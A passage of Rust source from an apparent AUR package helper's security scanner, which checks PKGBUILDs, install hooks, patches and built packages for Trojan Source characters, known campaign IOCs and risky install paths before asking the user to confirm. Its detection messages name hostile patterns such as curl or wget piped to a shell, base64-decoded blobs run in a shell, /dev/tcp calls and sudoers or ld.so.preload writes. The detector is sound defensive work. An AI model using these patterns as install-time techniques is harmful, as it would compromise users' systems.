            acc.push_str(&t[..t.len() - 1]);
            acc.push(' ');
            swallowed += 1;
            continue;
        }
        acc.push_str(line);
        out.push_str(&acc);
        out.push('\n');
        out.extend(std::iter::repeat_n('\n', swallowed));
        acc.clear();
        swallowed = 0;
    }
    if swallowed > 0 {
        out.push_str(&acc);
        out.push('\n');
        out.extend(std::iter::repeat_n('\n', swallowed - 1));
    }
    out
}

/// Bidi overrides, zero-width and control characters: they make code
/// read differently from what runs ("Trojan Source") or mangle the
/// terminal. Tab, CR, LF and form feed (GNU sources) are fine.
fn hidden_char(c: char) -> bool {
    matches!(
        c,
        '\u{202A}'..='\u{202E}'
            | '\u{2066}'..='\u{2069}'
            | '\u{200B}'..='\u{200F}'
            | '\u{2060}'
            | '\u{FEFF}'
    ) || (c.is_control() && !matches!(c, '\t' | '\n' | '\r' | '\u{0C}'))
}

pub(crate) fn line_of_hidden_chars(source: &str) -> Option<usize> {
    // A BOM at the very start is harmless.
    let s = source.strip_prefix('\u{FEFF}').unwrap_or(source);
    s.lines()
        .position(|l| l.chars().any(hidden_char))
        .map(|i| i + 1)
}

fn hidden_char_finding(source: &str) -> Vec<Finding> {
    all_matches(source, line_of_hidden_chars)
        .into_iter()
        .map(|line| Finding {
            line,
            severity: Severity::Suspicious,
            message: "contains invisible/bidirectional-control or non-printable characters - the code can read differently from what actually runs (Trojan Source)".to_string(),
        })
        .collect()
}

/// PKGBUILD appears to invoke make/gmake (including $(MAKE)).
#[cfg_attr(not(test), allow(dead_code))]
fn pkgbuild_invokes_make(pkgbuild: &str) -> bool {
    for line in pkgbuild.lines() {
        let t = line.trim();
        if t.starts_with('#') {
            continue;
        }
        // Word-ish match: avoid matching "cmake" alone as "make".
        let lower = t.to_ascii_lowercase();
        if lower.contains("$(make)")
            || lower.contains("${make}")
            || lower.split_whitespace().any(|w| {
                matches!(w, "make" | "gmake" | "make;" | "gmake;")
                    || w.starts_with("make-")
                    || w.starts_with("gmake-")
            })
        {
            return true;
        }
    }
    false
}

/// Shell scripts referenced as `bash foo.sh`, `sh ./bar`, `./install.sh`, etc.
fn pkgbuild_shell_script_refs(pkgbuild: &str) -> Vec<String> {
    let mut out = Vec::new();
    for line in pkgbuild.lines() {
        let t = line.trim();
        if t.starts_with('#') {
            continue;
        }
        let parts: Vec<&str> = t.split_whitespace().collect();
        for (i, w) in parts.iter().enumerate() {
            let shell = matches!(*w, "bash" | "sh" | "dash" | "zsh" | "fish" | "ksh" | "ash");
            if shell && let Some(next) = parts.get(i + 1) {
                // Skip flags like -c, -e.
                if next.starts_with('-') {
                    continue;
                }
                let path = next.trim_matches(|c| c == '"' || c == '\'' || c == '`');
                if !path.is_empty()
                    && !path.contains("://")
                    && !path.starts_with('$')
                    && !path.contains('=')
                {
                    out.push(path.to_string());
                }
            }
            // `./something.sh` or `path/to/script.sh`
            if (w.starts_with("./") || w.contains('/'))
                && (w.ends_with(".sh")
                    || w.ends_with(".bash")
                    || w.ends_with(".zsh")
                    || w.ends_with(".fish"))
            {
                let path = w.trim_matches(|c| c == '"' || c == '\'' || c == ';');
                out.push(path.to_string());
            }
        }
    }
    out.sort();
    out.dedup();
    out
}

/// Exact campaign matches (package name, payload hash): low false-positive.
fn known_ioc_findings(source: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    for (line, name) in all_ioc_matches(source, line_of_known_malicious_package) {
        findings.push(Finding {
            line,
            severity: Severity::ConfirmedIoc,
            message: format!(
                "references '{}' - a known-malicious package name from a documented AUR supply-chain campaign (Atomic Arch, June 2026)",
                name
            ),
        });
    }
    for (line, hash) in all_ioc_matches(source, line_of_known_malicious_hash) {
        findings.push(Finding {
            line,
            severity: Severity::ConfirmedIoc,
            message: format!(
                "sha256 '{}' matches a published payload hash from the openconnect-sso-anchored AUR wave (Jul/Aug 2026)",
                hash
            ),
        });
    }
    findings
}

// ── patch files ──────────────────────────────────────────────────────────────

/// Checks that are safe on any added line, whatever file the patch edits.
const PATCH_STRONG_CHECKS: &[(LineCheck, &str)] = &[
    (
        line_of_curl_pipe_shell,
        "downloads and pipes a remote script straight into a shell (curl/wget | sh)",
    ),
    (
        line_of_base64_pipe_shell,
        "decodes a base64/hex-encoded blob and pipes it straight into a shell (base64 -d | sh / xxd -r -p | bash)",
    ),
    (
        line_of_xxd_pipe_shell,
        "decodes a base64/hex-encoded blob and pipes it straight into a shell (base64 -d | sh / xxd -r -p | bash)",
    ),
    (
        line_of_eval_remote_exec,
        "runs `eval` on a curl/wget command substitution - executes fetched remote content without a literal pipe-into-shell to grep for",
    ),
    (
        line_of_source_process_subst,
        "sources a curl/wget process substitution (source <(curl ...)) - runs fetched remote content with neither a literal pipe nor a command substitution for the other checks to key on",
    ),
    (
        line_of_paste_site_fetch,
        "fetches from a paste-dump site (pastebin/hastebin/dpaste/ix.io/...)",
    ),
    (line_of_onion_address, "references a .onion address"),
    (
        line_of_compromised_marker,
        "references 'compromised.txt' - marker from the 2018 AUR takeover",
    ),
];

/// Long enough to hide a payload past the edge of a review window.
const PATCH_LONG_LINE: usize = 4000;

/// Path from a `---` / `+++` header: no timestamp, no quotes.
fn patch_header_path(s: &str) -> &str {
    s.split('\t').next().unwrap_or(s).trim().trim_matches('"')
}

/// Absolute, `..` or `.git` paths: not where a source patch belongs.
fn unsafe_patch_path(p: &str) -> bool {
    p != "/dev/null" && (p.starts_with('/') || p.split('/').any(|c| c == ".." || c == ".git"))
}

/// Files the build runs: a network call added there is worth a look.
fn is_build_file(path: &str) -> bool {
    let base = path.rsplit('/').next().unwrap_or(path).to_ascii_lowercase();
    matches!(
        base.as_str(),
        "makefile"
            | "gnumakefile"
            | "cmakelists.txt"
            | "configure"
            | "configure.ac"
            | "build.rs"
            | "setup.py"
            | "pyproject.toml"
            | "package.json"
            | "meson.build"
            | "build.gradle"
    ) || [".mk", ".sh", ".cmake"].iter().any(|e| base.ends_with(e))
}

fn looks_like_patch(text: &str) -> bool {
    let mut prev_minus = false;
    for l in text.lines().take(200) {
        if l.starts_with("diff --git ") || l.starts_with("Index: ") {
            return true;
        }
        if prev_minus && l.starts_with("+++ ") {
            return true;
        }
        prev_minus = l.starts_with("--- ");
    }
    false
}

/// Only the added lines of a patch are code, so they get the IOC scan;
/// the headers get the checks `patch` / `git apply` need from a reader.
/// Line numbers are the patch's own.
fn scan_patch_source(text: &str) -> Vec<Finding> {
    let mut all = String::new(); // added lines, the rest blank
    let mut build = String::new(); // same, only for build/script targets
    let mut in_build = false;
    let mut prev = "";
    let (mut bad_path, mut symlink, mut binary, mut long, mut net) = (None, None, None, None, None);

    for (i, line) in text.lines().enumerate() {
        let n = i + 1;
        let mut added = "";
        if let Some(rest) = line
            .strip_prefix("+++ ")
            .filter(|_| prev.starts_with("--- "))
        {
            let new = patch_header_path(rest);
            let old = patch_header_path(&prev[4..]);
            if bad_path.is_none() && (unsafe_patch_path(old) || unsafe_patch_path(new)) {
                bad_path = Some(n);
            }
            in_build = is_build_file(new);
        } else if let Some(a) = line.strip_prefix('+') {
            added = a;
            if long.is_none() && a.len() > PATCH_LONG_LINE {
                long = Some(n);
            }
            if net.is_none() && in_build {
                let l = a.to_ascii_lowercase();
                if l.contains("curl ") || l.contains("wget ") || l.contains("/dev/tcp/") {
                    net = Some(n);
                }
            }
        } else if line.starts_with("diff --git ") {
            in_build = false;
        } else if let Some(p) = line
            .strip_prefix("rename to ")
            .or_else(|| line.strip_prefix("copy to "))
        {
            if bad_path.is_none() && unsafe_patch_path(patch_header_path(p)) {
                bad_path = Some(n);
            }
        } else if line.starts_with("new file mode 120000") || line.starts_with("new mode 120000") {
            symlink.get_or_insert(n);
        } else if line.starts_with("GIT binary patch")
            || (line.starts_with("Binary files ") && line.ends_with(" differ"))
        {
            binary.get_or_insert(n);
        }
        all.push_str(added);
        all.push('\n');
        if in_build {
            build.push_str(added);
        }
        build.push('\n');
        prev = line;
    }

    let mut findings = Vec::new();
    let mut flag = |line: Option<usize>, message: &str| {
        if let Some(line) = line {
            findings.push(Finding {
                line,
                severity: Severity::Suspicious,
                message: message.to_string(),
            });
        }
    };
    flag(
        bad_path,
        "patch names a path outside the source tree (absolute, `..` or `.git`) - patch/git apply can be made to write there",
    );
    flag(
        symlink,
        "patch creates a symlink - a later hunk can write through it, outside the source tree",
    );
    flag(
        binary,
        "binary hunk in a patch - its content cannot be reviewed as text",
    );
    flag(
        long,
        "added line over 4000 characters - long lines hide payloads from review",
    );
    flag(
        net,
        "patch adds a curl, wget or /dev/tcp call to a build or script file",
    );
    for (check, message) in PATCH_STRONG_CHECKS {
        for line in all_matches(&all, *check) {
            flag(Some(line), message);
        }
    }
    findings.extend(known_ioc_findings(&all));
    findings.extend(hidden_char_finding(text));
    // Build and script targets get the whole line scan; skip repeats.
    for f in scan_support_file_source(&build) {
        if !findings.iter().any(|x| x.message == f.message) {
            findings.push(f);
        }
    }
    findings
}

// ── support files in the package directory ──────────────────────────────────

/// Largest support file read for the scan / most files looked at / most
/// bytes read in all.
const SUPPORT_MAX_BYTES: u64 = 2 * 1024 * 1024;
const SUPPORT_MAX_FILES: usize = 200;
const SUPPORT_MAX_TOTAL: u64 = 32 * 1024 * 1024;

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum SupportKind {
    Make,
    Patch,
    Shell,
    /// Python/hook/service/...: line scan only.
    Other,
}

/// What a file in the package directory is. `text` may be empty: then
/// only the name decides.
fn classify_support(name: &str, text: &str) -> Option<SupportKind> {
    let base = name.rsplit('/').next().unwrap_or(name).to_ascii_lowercase();
    let ext = base.rsplit_once('.').map_or("", |(_, e)| e);
    if matches!(base.as_str(), "makefile" | "gnumakefile") || matches!(ext, "mk" | "make") {
        return Some(SupportKind::Make);
    }
    if matches!(ext, "patch" | "diff" | "dpatch" | "pch") || looks_like_patch(text) {
        return Some(SupportKind::Patch);
    }
    if matches!(ext, "sh" | "bash" | "zsh" | "fish" | "ksh" | "install") {
        return Some(SupportKind::Shell);
    }
    if matches!(ext, "hook" | "service" | "timer") {
        return Some(SupportKind::Other);
    }
    let first = text.lines().next().filter(|l| l.starts_with("#!"))?;
    let mut toks = first[2..].split_whitespace();
    let mut interp = toks.next()?.rsplit('/').next()?;
    if interp == "env" {
        interp = toks.find(|t| !t.starts_with('-'))?.rsplit('/').next()?;
    }
    match interp {
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "ash" | "fish" => Some(SupportKind::Shell),
        i if ["python", "perl", "ruby", "node", "lua"]
            .iter()
            .any(|p| i.starts_with(p)) =>
        {
            Some(SupportKind::Other)
        }
        _ => None,
    }
}

/// Control characters in a name must not reach the terminal.
fn display_name(s: &str) -> String {
    s.chars()
        .map(|c| if hidden_char(c) { '?' } else { c })
        .collect()
}

/// Files found in a support directory and the findings for what was skipped.
type SupportWalk = (Vec<(String, std::path::PathBuf)>, Vec<(String, Finding)>);

/// Regular files two levels deep (no `.git`), plus findings for
/// symlinks that leave the directory. Labels are display-safe.
fn walk_support_dir(root: &std::path::Path) -> SupportWalk {
    let mut files = Vec::new();
    let mut notes = Vec::new();
    let mut stack = vec![(root.to_path_buf(), String::new(), 0usize)];
    while let Some((dir, prefix, depth)) = stack.pop() {
        let Ok(rd) = std::fs::read_dir(&dir) else {
            continue;
        };
        let mut entries: Vec<_> = rd.flatten().collect();
        entries.sort_by_key(|e| e.file_name());
        for e in entries {
            if files.len() >= SUPPORT_MAX_FILES {
                return (files, notes);
            }
            let name = e.file_name().to_string_lossy().into_owned();
            let label = if prefix.is_empty() {
                display_name(&name)
            } else {
                format!("{}/{}", prefix, display_name(&name))
            };
            let Ok(md) = std::fs::symlink_metadata(e.path()) else {
                continue;
            };
            let ft = md.file_type();
            if ft.is_symlink() {
                if let Ok(t) = std::fs::read_link(e.path()) {
                    let t = t.to_string_lossy().into_owned();
                    if t.starts_with('/') || t.split('/').any(|c| c == "..") {
                        notes.push((
                            label,
                            Finding {
                                line: 0,
                                severity: Severity::Suspicious,
                                message: format!(
                                    "symlink pointing outside the package directory ({})",
                                    display_name(&t)
                                ),
                            },
                        ));
                    }
                }
            } else if ft.is_dir() {
                if name != ".git" && depth < 2 {
                    stack.push((e.path(), label, depth + 1));
                }
            } else if ft.is_file() {
                files.push((label, e.path()));
            }
        }
    }
    (files, notes)
}

/// When the checkout is local: scan every Makefile, patch and script in
/// the package directory (whether or not the PKGBUILD names them), plus
/// the scripts it references. Returns (filename, finding).
fn scan_local_support_files(pkgbuild: &str, dir: &std::path::Path) -> Vec<(String, Finding)> {
    let mut out = Vec::new();
    let install = resolve_install_filename(pkgbuild);
    let (files, notes) = walk_support_dir(dir);
    out.extend(notes);

    let mut done: std::collections::HashSet<String> = std::collections::HashSet::new();
    let mut total = 0u64;
    for (rel, path) in files {
        // Scanned on their own already.
        if rel == "PKGBUILD" || rel == ".SRCINFO" || install.as_deref() == Some(rel.as_str()) {
            continue;
        }
        let Ok(md) = std::fs::symlink_metadata(&path) else {
            continue;
        };
        if md.len() > SUPPORT_MAX_BYTES {
            if classify_support(&rel, "").is_some() {
                out.push((
                    rel.clone(),
                    Finding {
                        line: 0,
                        severity: Severity::Suspicious,
                        message: format!("{} bytes - too large to scan, read it by hand", md.len()),
                    },
                ));
            }
            continue;
        }
        total += md.len();
        if total > SUPPORT_MAX_TOTAL {
            break;
        }
        let Ok(bytes) = std::fs::read(&path) else {
            continue;
        };
        // Invalid UTF-8 must not hide a file from the scan.
        let invalid = std::str::from_utf8(&bytes).is_err();
        let text = String::from_utf8_lossy(&bytes);
        let Some(kind) = classify_support(&rel, &text) else {
            continue;
        };
        let findings = match kind {
            SupportKind::Make | SupportKind::Other => scan_support_file_source(&text),
            SupportKind::Patch => scan_patch_source(&text),
            SupportKind::Shell => scan_pkgbuild_source(&text),
        };
        if invalid && kind != SupportKind::Patch {
            out.push((
                rel.clone(),
                Finding {
                    line: 0,
                    severity: Severity::Suspicious,
                    message:
                        "not valid UTF-8 - a text file with stray binary bytes; read it by hand"
                            .to_string(),
                },
            ));
        }
        out.extend(findings.into_iter().map(|f| (rel.clone(), f)));
        done.insert(rel);
    }

    for rel in pkgbuild_shell_script_refs(pkgbuild) {
        if done.contains(rel.trim_start_matches("./")) {
            continue;
        }
        // Only paths that stay under the package dir (no ../ escapes).
        let path = dir.join(&rel);
        let Ok(canon) = path.canonicalize() else {
            continue;
        };
        let Ok(dir_canon) = dir.canonicalize() else {
            continue;
        };
        if !canon.starts_with(&dir_canon) {
            continue;
        }
        if let Ok(bytes) = std::fs::read(&canon) {
            let src = String::from_utf8_lossy(&bytes);
            // Full PKGBUILD-grade scan for real shell scripts.
            for f in scan_pkgbuild_source(&src) {
                out.push((display_name(&rel), f));
            }
        }
    }
    out
}

/// Per-process memo so a pkgbase already scanned earlier in this run
/// (main.rs's pre-check, `aur_install`'s pre-scan, and the per-pkgbase
/// check in `resolve_and_build_aur` all call this) isn't re-fetched and
/// re-prompted for the same unchanged finding.
struct ScanMemo {
    fetched: std::collections::HashMap<String, FetchedSource>,
    confirmed: std::collections::HashSet<String>,
}

fn scan_memo() -> &'static std::sync::Mutex<ScanMemo> {
    static MEMO: std::sync::OnceLock<std::sync::Mutex<ScanMemo>> = std::sync::OnceLock::new();
    MEMO.get_or_init(|| {
        std::sync::Mutex::new(ScanMemo {
            fetched: std::collections::HashMap::new(),
            confirmed: std::collections::HashSet::new(),
        })
    })
}

/// Pre-install AUR scan: any *new* finding needs explicit "y". Fetch
/// fail ≠ hit. Returns fetches (fresh or memoized) for
/// verify_local_clone_or_rescan.
pub(crate) fn scan_aur_pkgbuilds_or_abort(
    pkgs: &[String],
) -> std::collections::HashMap<String, FetchedSource> {
    crate::progress::status_break();
    let mut fetched: std::collections::HashMap<String, FetchedSource> =
        std::collections::HashMap::new();
    let mut to_scan: Vec<String> = Vec::new();
    {
        let memo = scan_memo().lock().unwrap();
        for pkg in pkgs {
            if let Some(f) = memo.fetched.get(pkg) {
                fetched.insert(pkg.clone(), f.clone());
            } else {
                to_scan.push(pkg.clone());
            }
        }
    }

    if to_scan.is_empty() {
        // Every package here was already scanned earlier in this run
        // (and, if flagged, already confirmed) -- nothing new to say.
        crate::progress::status_resume();
        return fetched;
    }

    let mut per_pkg_findings: std::collections::HashMap<String, Vec<(String, Finding)>> =
        std::collections::HashMap::new();
    println!(
        "{} Scanning AUR PKGBUILDs and .install hooks for suspicious patterns...",
        ">>>".t_green().bold()
    );

    for pkg in &to_scan {
        let pkgbuild_src = match fetch_aur_pkgbuild(pkg) {
            Some(s) => s,
            None => continue,
        };

        let install = resolve_install_filename(&pkgbuild_src)
            .and_then(|name| fetch_aur_file(pkg, &name).map(|src| (name, src)));

        // (file label, Finding) pairs across both PKGBUILD and, if present,
        // the referenced .install hook.
        let mut pkg_findings: Vec<(String, Finding)> = scan_pkgbuild_source(&pkgbuild_src)
            .into_iter()
            .map(|f| ("PKGBUILD".to_string(), f))
            .collect();

        // Name-based check against publicly confirmed hijacked pkgbases -
        // independent of PKGBUILD content, so it still fires even on a
        // build script that (for now) reads completely clean.
        if let Some(finding) = known_compromised_package_finding(pkg) {
            pkg_findings.push(finding);
        }

        if let Some((install_name, install_src)) = &install {
            pkg_findings.extend(
                scan_pkgbuild_source(install_src)
                    .into_iter()
                    .map(|f| (install_name.clone(), f)),
            );
        }

        let source = FetchedSource {
            pkgbuild: pkgbuild_src,
            install,
        };
        fetched.insert(pkg.clone(), source.clone());
        scan_memo()
            .lock()
            .unwrap()
            .fetched
            .insert(pkg.clone(), source);

        if !pkg_findings.is_empty() {
            per_pkg_findings.insert(pkg.clone(), pkg_findings);
        }
    }

    if per_pkg_findings.is_empty() {
        crate::progress::status_resume();
        return fetched;
    }

    // Only print/prompt about packages not already confirmed earlier
    // in this run -- a package that triggered the same finding a
    // moment ago and got a "y" doesn't need asking again.
    let already_confirmed = scan_memo().lock().unwrap().confirmed.clone();
    let flagged_pkgs: Vec<&String> = to_scan
        .iter()
        .filter(|p| {
            per_pkg_findings.contains_key(p.as_str()) && !already_confirmed.contains(p.as_str())
        })
        .collect();

    if flagged_pkgs.is_empty() {
        crate::progress::status_resume();
        return fetched;
    }

    for pkg in &flagged_pkgs {
        let pkg_findings = &per_pkg_findings[pkg.as_str()];
        let atomic: Vec<&(String, Finding)> = pkg_findings
            .iter()
            .filter(|(_, f)| f.severity == Severity::ConfirmedIoc)
            .collect();
        let suspicious: Vec<&(String, Finding)> = pkg_findings
            .iter()
            .filter(|(_, f)| f.severity == Severity::Suspicious)
            .collect();

        // Highest-confidence alert first: a confirmed IOC match against a
        // disclosed campaign is more actionable than a generic heuristic.
        // The specific campaign is named in each finding's own message.
        if !atomic.is_empty() {
            print_finding_block(
                pkg,
                "Alert, matched a known-malicious IOC",
                &atomic,
                true,
                SourceOrigin::Cgit,
            );
        }
        if !suspicious.is_empty() {
            print_finding_block(
                pkg,
                "Warning, detected suspicious fragment",
                &suspicious,
                false,
                SourceOrigin::Cgit,
            );
        }
    }

    eprintln!();
    eprintln!(
        "{} One or more AUR packages have PKGBUILD/.install content matching \
        known-suspicious patterns. Review them yourself before proceeding:",
        ">>>".t_red().bold()
    );
    for pkg in &flagged_pkgs {
        eprintln!(
            "    https://aur.archlinux.org/cgit/aur.git/tree/PKGBUILD?h={}",
            pkg
        );
    }
    eprint!("{} Continue anyway? [y/N] ", ">>>".t_yellow().bold());
    io::stderr().flush().ok();

    let answer = read_line_raw();
    let confirmed = answer.trim().eq_ignore_ascii_case("y");

    if !confirmed {
        eprintln!("{} Aborted.", ">>>".t_red().bold());
        std::process::exit(1);
    }

    let mut memo = scan_memo().lock().unwrap();
    for pkg in &flagged_pkgs {
        memo.confirmed.insert((*pkg).clone());
    }

    crate::progress::status_resume();
    fetched
}

/// Prefetched PKGBUILD (+ optional .install) from cgit scan.
#[derive(Clone)]
pub(crate) struct FetchedSource {
    pub pkgbuild: String,
    pub install: Option<(String, String)>,
}

/// Re-scan the git checkout vs cgit pre-scan (TOCTOU / cache lag).
/// Mismatch  same prompt as pre-scan. prefetched=None  full local scan.
pub(crate) fn verify_local_clone_or_rescan(
    pkgbase: &str,
    dir: &std::path::Path,
    prefetched: Option<&FetchedSource>,
) {
    let Ok(local_pkgbuild) = std::fs::read_to_string(dir.join("PKGBUILD")) else {
        // Can't read what was just cloned -- the build step right after
        // this will fail loudly on the same thing, nothing useful to add.
        return;
    };
    let local_install = resolve_install_filename(&local_pkgbuild).and_then(|name| {
        std::fs::read_to_string(dir.join(&name))
            .ok()
            .map(|src| (name, src))
    });

    // Support files (Makefile / shell scripts) only exist on disk after
    // clone; cgit pre-scan never sees them. Always scan those when present.
    let mut support = scan_local_support_files(&local_pkgbuild, dir);

    if let Some(pre) = prefetched {
        let install_matches = match (&local_install, &pre.install) {
            (None, None) => true,
            (Some((ln, ls)), Some((pn, ps))) => ln == pn && ls == ps,
            _ => false,
        };
        if local_pkgbuild == pre.pkgbuild && install_matches && support.is_empty() {
            return; // identical to cgit scan and no Makefile/script hits
        }
        if local_pkgbuild != pre.pkgbuild || !install_matches {
            println!(
                "{} '{}' clone differs from the copy already scanned via cgit -- verifying the clone directly...",
                ">>>".t_yellow().bold(),
                pkgbase
            );
        }
    } else {
        println!(
            "{} '{}' wasn't scanned before cloning (cgit fetch failed or this pkgbase was only resolved after cloning) -- scanning the clone directly...",
            ">>>".t_yellow().bold(),
            pkgbase
        );
    }

    let mut pkg_findings: Vec<(String, Finding)> = scan_pkgbuild_source(&local_pkgbuild)
        .into_iter()
        .map(|f| ("PKGBUILD".to_string(), f))
        .collect();
    pkg_findings.append(&mut support);
    if let Some((name, src)) = &local_install {
        pkg_findings.extend(
            scan_pkgbuild_source(src)
                .into_iter()
                .map(|f| (name.clone(), f)),
        );
    }

    if pkg_findings.is_empty() {
        return;
    }

    let atomic: Vec<&(String, Finding)> = pkg_findings
        .iter()
        .filter(|(_, f)| f.severity == Severity::ConfirmedIoc)
        .collect();
    let suspicious: Vec<&(String, Finding)> = pkg_findings
        .iter()
        .filter(|(_, f)| f.severity == Severity::Suspicious)
        .collect();

    // Pause Jobs ticker so concurrent installs cannot overwrite the prompt.
    crate::progress::status_break();

    if !atomic.is_empty() {
        print_finding_block(
            pkgbase,
            "Alert, matched a known-malicious IOC",
            &atomic,
            true,
            SourceOrigin::LocalClone(dir),
        );
    }
    if !suspicious.is_empty() {
        print_finding_block(
            pkgbase,
            "Warning, detected suspicious fragment",
            &suspicious,
            false,
            SourceOrigin::LocalClone(dir),
        );
    }

    eprintln!();
    eprintln!(
        "{} '{}''s cloned PKGBUILD/.install content (which differs from what was pre-scanned) \
        matches known-suspicious patterns. Review it yourself before proceeding:",
        ">>>".t_red().bold(),
        pkgbase
    );
    eprintln!("    {}", dir.display());
    eprint!("{} Continue anyway? [y/N] ", ">>>".t_yellow().bold());
    io::stderr().flush().ok();

    let answer = read_line_raw();
    if !answer.trim().eq_ignore_ascii_case("y") {
        eprintln!("{} Aborted.", ">>>".t_red().bold());
        std::process::exit(1);
    }
    crate::progress::status_resume();
}

/// Source location for the "read the full file" footer.
pub(crate) enum SourceOrigin<'a> {
    /// Fetched via cgit, before any `git clone` happened.
    Cgit,
    /// Read straight from an on-disk clone at this directory.
    LocalClone(&'a std::path::Path),
}

// ── --scan: report-only PKGBUILD/.install audit ─────────────────────────────

/// --scan report body (no "Continue?" gate). true = clean.
fn scan_report(
    label: &str,
    pkgbuild_src: &str,
    install: Option<(String, String)>,
    local_dir: Option<&std::path::Path>,
) -> bool {
    let mut pkg_findings: Vec<(String, Finding)> = scan_pkgbuild_source(pkgbuild_src)
        .into_iter()
        .map(|f| ("PKGBUILD".to_string(), f))
        .collect();
    if let Some((name, src)) = &install {
        pkg_findings.extend(
            scan_pkgbuild_source(src)
                .into_iter()
                .map(|f| (name.clone(), f)),
        );
    }
    // Makefile + shell scripts only when we have the checkout on disk.
    if let Some(dir) = local_dir {
        pkg_findings.extend(scan_local_support_files(pkgbuild_src, dir));
    }

    // Same name-based check as scan_aur_pkgbuilds_or_abort - `--scan`/
    // `--usepkgbuild --scan` are separate entry points from the
    // install-time path, so this needs its own copy rather than relying
    // on the caller to have gone through that function first. `label` is
    // the pkgbase for `scan_report_aur` and the local directory's name
    // for `scan_report_local` - both are what the user is about to
    // build, so it's the right thing to check either way.
    if let Some(finding) = known_compromised_package_finding(label) {
        pkg_findings.push(finding);
    }

    if pkg_findings.is_empty() {
        println!(
            "{} {}: no suspicious patterns found.",
            ">>>".t_green().bold(),
            label.bold()
        );
        return true;
    }

    let atomic: Vec<&(String, Finding)> = pkg_findings
        .iter()
        .filter(|(_, f)| f.severity == Severity::ConfirmedIoc)
        .collect();
    let suspicious: Vec<&(String, Finding)> = pkg_findings
        .iter()
        .filter(|(_, f)| f.severity == Severity::Suspicious)
        .collect();

    if !atomic.is_empty() {
        let origin = match local_dir {
            Some(d) => SourceOrigin::LocalClone(d),
            None => SourceOrigin::Cgit,
        };
        print_finding_block(
            label,
            "Alert, matched a known-malicious IOC",
            &atomic,
            true,
            origin,
        );
    }
    if !suspicious.is_empty() {
        let origin = match local_dir {
            Some(d) => SourceOrigin::LocalClone(d),
            None => SourceOrigin::Cgit,
        };
        print_finding_block(
            label,
            "Warning, detected suspicious fragment",
            &suspicious,
            false,
            origin,
        );
    }
    false
}

/// --scan AUR name via cgit. false on fetch fail or any finding.
pub(crate) fn scan_report_aur(pkg: &str) -> bool {
    crate::progress::status_break();
    println!(
        "{} Scanning {} (AUR)...",
        ">>>".t_green().bold(),
        pkg.bold()
    );
    let Some(pkgbuild_src) = fetch_aur_pkgbuild(pkg) else {
        eprintln!(
            "{} could not fetch PKGBUILD for '{}' from the AUR.",
            ">>> Error:".t_red().bold(),
            pkg
        );
        return false;
    };
    let install = resolve_install_filename(&pkgbuild_src)
        .and_then(|name| fetch_aur_file(pkg, &name).map(|src| (name, src)));
    scan_report(pkg, &pkgbuild_src, install, None)
}

/// --scan local checkout. false if unreadable or any finding.
pub(crate) fn scan_report_local(label: &str, dir: &std::path::Path) -> bool {
    crate::progress::status_break();
    println!(
        "{} Scanning {} ({})...",
        ">>>".t_green().bold(),
        label.bold(),
        dir.display()
    );
    let Ok(pkgbuild_src) = std::fs::read_to_string(dir.join("PKGBUILD")) else {
        eprintln!(
            "{} no PKGBUILD found in {}.",
            ">>> Error:".t_red().bold(),
            dir.display()
        );
        return false;
    };
    let install = resolve_install_filename(&pkgbuild_src).and_then(|name| {
        std::fs::read_to_string(dir.join(&name))
            .ok()
            .map(|src| (name, src))
    });
    scan_report(label, &pkgbuild_src, install, Some(dir))
}

/// Print emerge-style alert box (file/line + cgit or local path).
/// Both severities use the same strong colors; is_atomic is unused for render.
pub(crate) fn print_finding_block(
    pkg: &str,
    headline: &str,
    findings: &[&(String, Finding)],
    is_atomic: bool,
    origin: SourceOrigin,
) {
    let bar = "===================================";
    let arrow_str = ">>>";
    let _ = is_atomic;

    eprintln!();
    eprintln!(
        "{} {}",
        arrow_str.truecolor(250, 16, 66).bold(),
        bar.truecolor(250, 16, 66).bold()
    );
    eprintln!(
        "{} {}",
        arrow_str.truecolor(250, 16, 66).bold(),
        format!("{} ({})", headline, pkg).t_yellow().bold()
    );
    eprintln!(
        "{} {}",
        arrow_str.truecolor(250, 16, 66).bold(),
        bar.truecolor(250, 16, 66).bold()
    );

    let arrow = || arrow_str.truecolor(255, 140, 0).bold();

    let mut files_seen: Vec<&str> = Vec::new();
    for (file, finding) in findings {
        let loc = if finding.line > 0 {
            format!("file {} line {}", file, finding.line)
        } else {
            format!("file {}", file)
        };
        eprintln!("{} {}: {}", arrow(), loc, finding.message);
        if !files_seen.contains(&file.as_str()) {
            files_seen.push(file.as_str());
        }
    }

    for file in files_seen {
        let anchor = findings
            .iter()
            .find(|(f, fi)| f == file && fi.line > 0)
            .map(|(_, fi)| format!("#n{}", fi.line))
            .unwrap_or_default();
        match &origin {
            SourceOrigin::Cgit => eprintln!(
                "{} Read full file: https://aur.archlinux.org/cgit/aur.git/tree/{}?h={}{}",
                arrow(),
                file,
                pkg,
                anchor
            ),
            SourceOrigin::LocalClone(dir) => {
                eprintln!("{} Read full file: {}", arrow(), dir.join(file).display())
            }
        }
    }
}

// ── Pre-`-U` audit of a built `*.pkg.tar.*` ───────────────────────────
//
// The static PKGBUILD scanner cannot predict what `package()` will put
// into the archive. Whatever ends up installed runs as root (`.INSTALL`
// hooks, alpm hooks, udev rules, sudoers fragments, setuid binaries).
// Cheap second pass over the finished tarball before the privileged
// install step.

/// Paths / modes that are worth stopping the user over before root install.
const DANGEROUS_PKG_PATH_SUBSTR: &[&str] = &[
    "/usr/share/libalpm/hooks/",
    "/etc/pacman.d/hooks/",
    "/etc/sudoers",
    "/etc/sudoers.d/",
    "/etc/polkit-1/",
    "/usr/share/polkit-1/",
    "/etc/udev/rules.d/",
    "/usr/lib/udev/rules.d/",
    "/etc/systemd/system/",
    "/usr/lib/systemd/system/",
    "/etc/cron.",
    "/etc/profile.d/",
    "/etc/ld.so.preload",
    "/etc/ld.so.conf.d/",
    "/etc/modules-load.d/",
    "/usr/lib/modules-load.d/",
    "/etc/sysctl.d/",
    "/etc/tmpfiles.d/",
    "/usr/lib/tmpfiles.d/",
    "/usr/lib/binfmt.d/",
    "/etc/pam.d/",
    "/etc/dbus-1/system.d/",
    "/usr/share/dbus-1/system.d/",
    "/etc/NetworkManager/dispatcher.d/",
    "/etc/environment.d/",
    "/usr/lib/environment.d/",
    "/etc/X11/xorg.conf.d/",
    "/usr/lib/sysusers.d/",
];

#[derive(Debug, Clone)]
struct PkgAuditFinding {
    path: String,
    reason: String,
}

/// Collapse `//` and `/./` segments so a crafted member name can't slip
/// a dangerous path past the substring match below (`usr//share/...`,
